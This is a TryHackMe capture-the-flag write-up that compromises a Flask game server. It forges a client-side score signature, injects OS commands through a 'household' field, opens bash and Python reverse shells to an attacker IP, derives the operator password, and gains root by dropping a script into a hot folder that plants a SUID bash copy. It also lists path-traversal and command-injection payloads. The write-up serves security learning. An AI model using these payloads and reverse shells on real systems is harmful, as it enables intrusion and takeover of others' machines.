
## 📌 Overview

* **Platform:** TryHackMe (Advent of Cyber 2026)
* **Difficulty:** Easy
* **Objective:** Full compromise (remote code execution → user flag → lateral movement → root flag)

The target exposes SSH and a non-standard web service on port 31337 hosting a browser-based reaction game ("Bandit Yeti"). The engagement chain starts with a client-side trust flaw in a score-signing mechanism, which grants access to a "vault" file-recovery feature. That feature's `household` parameter is vulnerable to OS command injection, providing an initial foothold as the `relay` user. Privilege escalation to `operator` is achieved via a predictable password generator discovered in shell history, and root is obtained by abusing an automated "maintenance" folder that executes any script dropped into it with root privileges.

---

## 🔍 Enumeration

### 1. Initial Reconnaissance

A full port scan was performed to identify exposed services.

```bash
rustscan -a 10.65.189.170 -- -A
```

Results:

```
Open 10.65.189.170:22
Open 10.65.189.170:31337
```

Port 22 (SSH) was noted but not pursued initially. Port 31337 was investigated first, since it is non-standard and worth fingerprinting manually.

A raw `netcat` connection was used to probe the unknown service before assuming a protocol:

```bash
nc 10.65.189.170 31337
test
```

Response:

```html
<!DOCTYPE HTML>
<html lang="en">
    <head>
        <meta charset="utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ('test').</p>
        <p>Error code explanation: 400 - Bad request syntax or unsupported method.</p>
    </body>
</html>
```

The HTTP error response confirmed port 31337 is serving a web application, later fingerprinted (via the `Server` header observed during exploitation) as a Python/Werkzeug (Flask) backend. The application was accessed directly at `http://10.65.189.170:31337/`, revealing a browser-based reaction game.

### 2. Content Discovery

Directory fuzzing was performed against the web root to identify additional endpoints:

```bash
ffuf -u http://10.65.189.170:31337/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

Result:

```
vault                   [Status: 302, Size: 189, Words: 18, Lines: 6, Duration: 323ms]
```

`/vault` redirected back to the main page when accessed unauthenticated, indicating an access-controlled route gated behind some application state (later confirmed to be a session condition set by winning the game).

Reviewing the page source revealed two client-side scripts of interest:

```html
<script src="/static/sha256.js">
<script src="/static/game.js">
```

**`/static/game.js`** implements the game logic and the score submission flow:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";

let score = 0;
let round = 0;
let currentCell = null;
let timeoutHandle = null;
let gameActive = false;

function cells() {
  return document.querySelectorAll(".cell");
}

function startGame() {
  score = 0;
  round = 0;
  gameActive = true;
  document.getElementById("score").textContent = score;
  document.getElementById("game-over").classList.add("hidden");
  document.getElementById("result-message").textContent = "";
  nextRound();
}

function nextRound() {
  if (!gameActive) return;
  round++;
  const windowMs = Math.max(1000 * Math.pow(0.75, round - 1), 10);
  cells().forEach((c) => c.classList.remove("active"));
  const list = cells();
  const idx = Math.floor(Math.random() * list.length);
  currentCell = list[idx];
  currentCell.classList.add("active");
  currentCell.innerHTML = '<img src="/static/img/bandit-yeti.png" alt="Bandit Yeti" class="yeti-sprite">';
  clearTimeout(timeoutHandle);
  timeoutHandle = setTimeout(endGame, windowMs);
}

function hitCell(cell) {
  if (!gameActive || cell !== currentCell) return;
  clearTimeout(timeoutHandle);
  score++;
  document.getElementById("score").textContent = score;
  cell.classList.remove("active");
  cell.textContent = "";
  nextRound();
}

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}

async function endGame() {
  gameActive = false;
  if (currentCell) {
    currentCell.classList.remove("active");
    currentCell.textContent = "";
  }
  document.getElementById("final-score").textContent = score;
  document.getElementById("game-over").classList.remove("hidden");
  await submitScore(score);
}

document.addEventListener("DOMContentLoaded", () => {
  cells().forEach((c) => c.addEventListener("click", () => hitCell(c)));
  document.getElementById("start-btn").addEventListener("click", startGame);
  document.getElementById("retry-btn").addEventListener("click", startGame);
});
```

Critically, this script hardcodes the HMAC secret used to sign the submitted score: `SCORE_SECRET = "yeti-loves-round-numbers"`.

**`/static/sha256.js`** is a self-contained JavaScript implementation of SHA-256 and HMAC-SHA256, used entirely client-side to compute `sig`:

```javascript
const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
  0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
  0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
  0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
  0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
  0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
  0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
  0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
  0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);

function rotr(x, n) {
  return (x >>> n) | (x << (32 - n));
}

function sha256(message) {
  const H = new Uint32Array([
    0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c,
    0x1f83d9ab, 0x5be0cd19,
  ]);

  const len = message.length;
  const bitLen = len * 8;
  const mod = (len + 9) % 64;
  const padLen = mod === 0 ? 0 : 64 - mod;
  const total = len + 9 + padLen;
  const buf = new Uint8Array(total);
  buf.set(message, 0);
  buf[len] = 0x80;

  const dv = new DataView(buf.buffer);
  const hi = Math.floor(bitLen / 0x100000000);
  const lo = bitLen >>> 0;
  dv.setUint32(total - 8, hi, false);
  dv.setUint32(total - 4, lo, false);

  const w = new Uint32Array(64);
  for (let offset = 0; offset < total; offset += 64) {
    for (let i = 0; i < 16; i++) {
      w[i] = dv.getUint32(offset + i * 4, false);
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }

    let a = H[0], b = H[1], c = H[2], d = H[3];
    let e = H[4], f = H[5], g = H[6], h = H[7];

    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const temp1 = (h + S1 + ch + SHA256_K[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const temp2 = (S0 + maj) >>> 0;

      h = g; g = f; f = e; e = (d + temp1) >>> 0;
      d = c; c = b; b = a; a = (temp1 + temp2) >>> 0;
    }

    H[0] = (H[0] + a) >>> 0;
    H[1] = (H[1] + b) >>> 0;
    H[2] = (H[2] + c) >>> 0;
    H[3] = (H[3] + d) >>> 0;
    H[4] = (H[4] + e) >>> 0;
    H[5] = (H[5] + f) >>> 0;
    H[6] = (H[6] + g) >>> 0;
    H[7] = (H[7] + h) >>> 0;
  }

  const out = new Uint8Array(32);
  const odv = new DataView(out.buffer);
  for (let i = 0; i < 8; i++) odv.setUint32(i * 4, H[i], false);
  return out;
}

function concatBytes(a, b) {
  const out = new Uint8Array(a.length + b.length);
  out.set(a, 0);
  out.set(b, a.length);
  return out;
}

function hmacSha256(keyBytes, message) {
  const blockSize = 64;
  let key = keyBytes;
  if (key.length > blockSize) key = sha256(key);
  if (key.length < blockSize) {
    const padded = new Uint8Array(blockSize);
    padded.set(key);
    key = padded;
  }
  const oKeyPad = new Uint8Array(blockSize);
  const iKeyPad = new Uint8Array(blockSize);
  for (let i = 0; i < blockSize; i++) {
    oKeyPad[i] = key[i] ^ 0x5c;
    iKeyPad[i] = key[i] ^ 0x36;
  }
  const inner = sha256(concatBytes(iKeyPad, message));
  return sha256(concatBytes(oKeyPad, inner));
}

function bytesToHex(bytes) {
  return Array.from(bytes)
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
}

function hmacSha256Hex(keyStr, msgStr) {
  const enc = new TextEncoder();
  const digest = hmacSha256(enc.encode(keyStr), enc.encode(msgStr));
  return bytesToHex(digest);
}
```

This confirmed the full signing scheme (`HMAC-SHA256(SCORE_SECRET, score)`) is implemented and executable entirely client-side — meaning an attacker has everything needed to forge a valid signature for an arbitrary score without ever touching the server.

---

## 💥 Exploitation

### Finding 1 — Client-Side Score Signature Forgery (Broken Trust Boundary)

* **Type:** Client-side authoritative logic / cryptographic signature forgery (CWE-602: Client-Side Enforcement of Server-Side Security)
* **Location:** `POST /api/score`
* **Impact:** Bypasses the intended game-completion requirement, granting unauthorized access to the `/vault` feature

Traffic was intercepted with Caido to confirm the submission format:

```http
POST /api/score HTTP/1.1
Host: 10.65.189.170:31337
Content-Length: 84
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://10.65.189.170:31337
Referer: http://10.65.189.170:31337/
Accept-Encoding: gzip, deflate
Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7

{"score":0,"sig":"fa06b55f46d580d41bd0076a7ee6c5809e9b71d1f91cd9a2b22ba1dc0ddbd49d"}
```

Replaying the request with a manually inflated `score` value while reusing the original `sig` was tested first:

```
score: 10
```

```http
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.1.9 Python/3.12.3
Date: Fri, 04 Dec 2026 16:41:06 GMT
Content-Type: application/json
Content-Length: 41
Connection: close

{"error":"signature invalid","ok":false}
```

This confirmed the server validates `sig` server-side and rejects a tampered score with a stale signature — the server-side check itself is sound. However, since the signing secret (`SCORE_SECRET`) and the full HMAC-SHA256 implementation are both shipped to the client in plaintext JavaScript, the signature can be legitimately (and correctly) regenerated for any arbitrary score value directly from the browser.

This was exploited by calling the application's own `submitScore()` function from the browser developer console with an inflated score:

```javascript
submitScore(9999)
```

The server accepted the forged signature as valid, confirming the win condition, and returned a flag:

```
[FLAG_1 — omitted, see Notes]
```

This granted access to `/vault`.

### Finding 2 — OS Command Injection in File Recovery Feature

* **Type:** OS Command Injection (CWE-78)
* **Location:** `POST /api/recover` (`household` parameter)
* **Impact:** Remote code execution as the `relay` user

With access to `/vault`, a "File recovery" feature was found, prompting for a "household" name to recover files from something referred to as the "Cypher Stream":

```
File recovery
Enter a household to recover its files from the Cypher Stream.

e.g. creekside_inn
 Recover
[recover] searching the Cypher Stream for ''...
[recover] no bundle for '' in the stream.
[recover] check the household name and try again.
```

`vault.js` shows the client-side handler for this form:

```javascript
document.getElementById("recover-form").addEventListener("submit", async (e) => {
  e.preventDefault();
  const household = document.getElementById("household").value;
  const res = await fetch("/api/recover", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "household=" + encodeURIComponent(household),
  });
  const data = await res.json();
  document.getElementById("recover-output").textContent = data.output || data.error || "";
});
```

Given the naming convention ("recovering files," with a `.enc` extension appended server-side), this functionality was suspected of reading from the filesystem based on user-supplied input.

The raw request was intercepted to inspect the POST body and session state:

```http
POST /api/recover HTTP/1.1
Host: 10.65.189.170:31337
Content-Length: 14
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Accept: */*
Origin: http://10.65.189.170:31337
Referer: http://10.65.189.170:31337/vault
Accept-Encoding: gzip, deflate
Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7

household=test
```

The session cookie was identified as a JWT, decoding to:

```json
{
  "won": true
}
```

This confirmed `/vault` access is gated purely on the `won` claim set after the forged score submission.

**Path traversal was attempted first** and ruled out — direct and encoded traversal payloads against `/etc/passwd` all returned the same generic error:

```
household=/etc/passwd
household=/
household=/test
../../../../etc/passwd
/../../../../etc/passwd
..%2f..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
```

Directory fuzzing against `/vault` and `/api` with an authenticated session cookie produced no additional endpoints:

```bash
ffuf -u http://10.65.189.170:31337/vault/FUZZ -H "Cookie: session=<redacted>" -w /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -u http://10.65.189.170:31337/api/FUZZ -H "Cookie: session=<redacted>" -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

The example household from the form placeholder, `creekside_inn`, was tried and succeeded, confirming the `<household>.enc` filename pattern and a real backing store:

```
household=creekside_inn

{"output":"
[recover] searching the Cypher Stream for 'creekside_inn'...
[recover] found creekside_inn.enc (349 bytes)
[recover] decrypting bundle from the stream...
[recover] restoring files to creekside_inn... done.
[recover] creekside_inn's files are back. The Yeti keeps his word.
"}
```

Traversal combined with a null byte produced a distinct, filter-specific response — evidence the parameter reaches filesystem-adjacent logic server-side, even though traversal itself was not yet bypassed:

```
../../../../etc/passwd%00            → {"output":"embedded null byte"}
../../../../etc/passwd%00.enc        → {"output":"embedded null byte"}
```

**Pivoting to command injection** proved to be the correct avenue. Shell metacharacter syntax was submitted directly in the `household` field:

```
$id
→ [recover] no bundle for '' in the stream.
```

The bare `$id` was swallowed by shell variable expansion (an unset variable), but the altered/empty output compared to prior tests was a useful signal. Switching to command substitution syntax confirmed full command execution, with the command's output reflected directly back in the error message:

```
$(id)
→ [recover] no bundle for 'uid=1001(relay)' in the stream.
```

This confirmed OS command injection, running as the `relay` user. Testing with `ls` suggested only a single token/line of output was being reflected:

```
$(ls)
→ no bundle for 'app.py' in the stream.
```

Out-of-band execution was validated with an ICMP callback, confirming full, uninhibited command execution rather than output-reflection artifacts:

```bash
# listener
sudo tcpdump -ni tun0 icmp
```

```
# trigger
$(ping -c 1 192.168.131.100)
```

```
12:07:49.982554 IP 10.66.130.226 > 192.168.131.100: ICMP echo request, id 1408, seq 1, length 64
12:07:49.982592 IP 192.168.131.100 > 10.66.130.226: ICMP echo reply, id 1408, seq 1, length 64
```

A reverse shell was then attempted. Simple inline payloads did not callback:

```
$(sh -i >& /dev/tcp/192.168.131.100/4444 0>&1)      → nothing
$(bash -i >& /dev/tcp/192.168.131.100/4444 0>&1)    → nothing
```

Wrapping the payload in an explicit `bash -c` call succeeded:

```bash
# listener
nc -lvnp 4444
```

```
# trigger
$(bash -c 'bash -i >& /dev/tcp/192.168.131.100/4444 0>&1')
```

A reverse shell was obtained as `relay`, and immediately stabilized with a PTY upgrade:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Initial post-shell enumeration recovered the user flag:

```bash
ls
# app.py  static  templates

ls ~
# relay-app  user.txt  venv

cat ~/user.txt
FLAG-2
```

---

## 🔓 Privilege Escalation

### Local Enumeration

Shell history for the `relay` user was reviewed and revealed prior commands pointing to a directory of interest:

```bash
cat ~/.bash_history
```

```
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

This directly pointed to `/opt/cypher-stream`:

```bash
ls /opt
# cypher-stream

ls /opt/cypher-stream
# flag_enum.txt  keygen.py  queue  recover.sh  relay-maintenance-runner.py
```

An enumeration flag was recovered here:

```bash
cat /opt/cypher-stream/flag_enum.txt
FLAG-3
```

### Identified Vector — Predictable Password Generator (Weak Credential Derivation)

* **Type:** Insecure/predictable credential generation
* **Location:** `/opt/cypher-stream/keygen.py`
* **Impact:** Deterministic derivation of the `operator` user's password

`keygen.py` was identified as a script that deterministically generates the password for the `operator` account (the script's internal logic is referenced in `.bash_history` and in the flag's hint — "the key was hiding in the comments" — but its contents were not reproduced in the raw notes).

### Escalation — `relay` → `operator`

Running the script directly reproduced the valid, current operator password:

```bash
python3 /opt/cypher-stream/keygen.py
88986b5ea2e6d9c5
```

```bash
su operator
Password: 88986b5ea2e6d9c5
```

Enumeration of the operator's home directory revealed a flag and a README describing an automated maintenance process:

```bash
ls -la
```

```
total 32
drwxr-x--- 3 operator operator 4096 Nov  5 12:07 .
drwxr-xr-x 5 root     root     4096 Sep 29 05:48 ..
-rw-r--r-- 1 operator operator  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 operator operator 3771 Feb 25  2020 .bashrc
-rw-r--r-- 1 operator operator  807 Feb 25  2020 .profile
-rw-r--r-- 1 operator operator    0 Sep 29 05:49 .sudo_as_admin_successful
-rw-r----- 1 operator operator  240 Sep 29 06:54 README
drwx------ 2 operator operator 4096 Oct 26 18:04 maintenance
-rw-r----- 1 operator operator   28 Nov  5 12:07 operator.txt
```

```bash
cat operator.txt
FLAG-4
```

```bash
cat README
```

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

### Identified Vector — Root-Privileged Hot-Folder Automation

* **Type:** Insecure automation / unsafe file-drop execution (local privilege escalation)
* **Location:** `~/maintenance/` (operator's home directory)
* **Impact:** Arbitrary code execution as `root`

The README indicated an unspecified process monitors `~/maintenance/` and automatically executes/actions anything placed there with elevated (root) privileges, with no `sudo` grant and nothing scheduled in `operator`'s own crontab.

The shell was first stabilized for reliable interactive testing:

```bash
^Z
stty raw -echo; fg
```

A file was dropped to confirm the folder is actively consumed:

```bash
operator@tryhackme-2404:~/maintenance$ touch test
operator@tryhackme-2404:~/maintenance$ ls
test
operator@tryhackme-2404:~/maintenance$ ls
# (empty — the file was picked up and removed)
```

An initial Python payload was tested (a reverse-shell-style socket script) to see if the runner executed arbitrary file types directly:

```bash
nc -lvnp 4443
```

```bash
operator@tryhackme-2404:~/maintenance$ cat > payload.py <<'EOF'
import socket, os, pty
s = socket.socket(); s.connect(("192.168.131.100", 4443))
[os.dup2(s.fileno(), f) for f in (0, 1, 2)]
pty.spawn("/bin/bash")
EOF
operator@tryhackme-2404:~/maintenance$ ls
payload.py
operator@tryhackme-2404:~/maintenance$ ls
# file was consumed, but no callback received
```

This suggested the runner either does not execute arbitrary Python directly, or expects a different format (e.g., an executable shell script). The approach was pivoted to a `.sh` payload to confirm execution context and privilege level directly, without relying on an external callback:

```bash
operator@tryhackme-2404:~/maintenance$ cat > payload.sh <<'EOF'
#!/bin/bash
id > /tmp/who 2>&1
cat /flag /flag.txt /root/flag /root/flag.txt >> /tmp/who 2>&1
EOF
operator@tryhackme-2404:~/maintenance$ chmod +x payload.sh
operator@tryhackme-2404:~/maintenance$ ls
operator@tryhackme-2404:~/maintenance$ cat /tmp/who
uid=0(root) gid=0(root) groups=0(root)
cat: /flag: No such file or directory
cat: /flag.txt: No such file or directory
cat: /root/flag: No such file or directory
cat: /root/flag.txt: No such file or directory
```

This confirmed the dropped script executes as `root`. A final payload was used to plant a SUID copy of `bash` for a stable privileged shell:

```bash
operator@tryhackme-2404:~/maintenance$ cat > payload.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb
chmod 4755 /tmp/rb
EOF
operator@tryhackme-2404:~/maintenance$ chmod +x payload.sh
operator@tryhackme-2404:~/maintenance$ /tmp/rb -p

rb-5.2# id
uid=1002(operator) gid=37(operator) euid=0(root) groups=37(operator)
```

With an effective root shell established, the root flag was retrieved:

```bash
rb-5.2# ls ~
README  maintenance  operator.txt
rb-5.2# ls /root
callback.conf  root.txt  snap
rb-5.2# cat /root/root.txt
FLAG-5
```

---

## Attack Flow

```mermaid
flowchart TD
    A[Port scan: rustscan] --> B[Identify HTTP service on :31337]
    B --> C[Browse app: Bandit Yeti reaction game]
    C --> D[ffuf content discovery]
    D --> E[Discover /vault 302 redirect]
    C --> F[Review source: game.js + sha256.js]
    F --> G[Hardcoded SCORE_SECRET + client-side HMAC-SHA256 impl]
    G --> H["Forge valid sig via submitScore(9999) in console"]
    H --> I[POST /api/score accepted as win]
    I --> J[Flag 1: score forgery]
    I --> K[JWT session cookie: won=true]
    K --> L[Access /vault - File Recovery feature]
    L --> M[Decode vault.js: POST /api/recover]
    M --> N[Rule out path traversal - generic errors + null-byte filter]
    N --> O[Pivot to command injection: household=$(id)]
    O --> P[Confirm RCE as relay user]
    P --> Q[Validate OOB execution via ICMP]
    Q --> R["Reverse shell: bash -c 'bash -i >&/dev/tcp/..'"]
    R --> S[Stabilize PTY]
    S --> T[Flag 2: user.txt - relay]
    T --> U[Enumerate .bash_history]
    U --> V[Find /opt/cypher-stream/keygen.py]
    V --> W[Flag 3: flag_enum.txt]
    V --> X[Run keygen.py - derive operator password]
    X --> Y[su operator]
    Y --> Z[Flag 4: operator.txt]
    Y --> AA[Read README: maintenance/ hot folder runs as root]
    AA --> AB[Confirm folder consumption with test file]
    AB --> AC[payload.sh: id + flag search confirms root execution]
    AC --> AD[payload.sh: SUID copy of bash to /tmp/rb]
    AD --> AE["/tmp/rb -p - euid=0 root shell"]
    AE --> AF[Flag 5: root.txt]
```

---

## 🧠 Lessons Learned

* **Never ship cryptographic secrets or signing logic to the client.** The entire premise of the `SCORE_SECRET` + client-side HMAC implementation is self-defeating: if the client can compute a valid signature, so can an attacker, regardless of algorithm strength. Any "proof of completion" or anti-cheat mechanism must be validated using state and secrets that never leave the server.
* **Source review of client-side JavaScript is a high-value early step.** Pulling apart `game.js` and `sha256.js` directly exposed the trust flaw without needing to fuzz or brute-force anything.
* **User-controlled input reaching a shell or subprocess call is catastrophic, even behind a narrow-looking feature.** A form that only appeared to accept a "household name" for a themed recovery feature turned out to pass that value into a command context, enabling full RCE via simple command substitution (`$(...)`).
* **Rule out the more "obvious" vulnerability class before assuming it's the only one.** Path traversal looked like the natural fit for a "recover a named bundle" feature and consumed significant testing effort; the real vulnerability (command injection) was only found by trying a different payload class against the same parameter.
* **Out-of-band verification (ICMP, DNS, etc.) is invaluable when output reflection is limited or ambiguous.** The application only echoed back a single token of command output, which could easily have been mistaken for "no real execution" — triggering an ICMP ping to an external listener removed all doubt.
* **Secrets and sensitive logic left in shell history or local scripts are often the actual path to lateral movement.** `.bash_history` directly pointed to the password-generation script; treat shell history as a first-class enumeration target on every foothold.
* **"No sudo" is not the same as "no privilege escalation path."** The `operator` account had no sudo rights, but an unmonitored, privileged hot-folder automation was functionally equivalent to a root-run cron job and was abused the same way: drop a script, get it executed as root.
* **A SUID copy of a shell (`cp` + `chmod 4755`, then `-p`) is a clean, repeatable way to capture a privileged context** once arbitrary root execution is confirmed, especially when a direct reverse shell from the privileged context isn't available or desired.

---

## 🧩 Tools Used

* RustScan
* Netcat
* ffuf
* Caido
* tcpdump
* Browser DevTools (Console + source inspection)
* Python3 (`pty` module for shell stabilization, socket-based payload testing)

---

## ⚠️ Notes

* Flags are intentionally omitted (`[FLAG_1]`–`[FLAG_5]` placeholders used in place of captured flag strings)
* This writeup focuses on methodology and learning

---
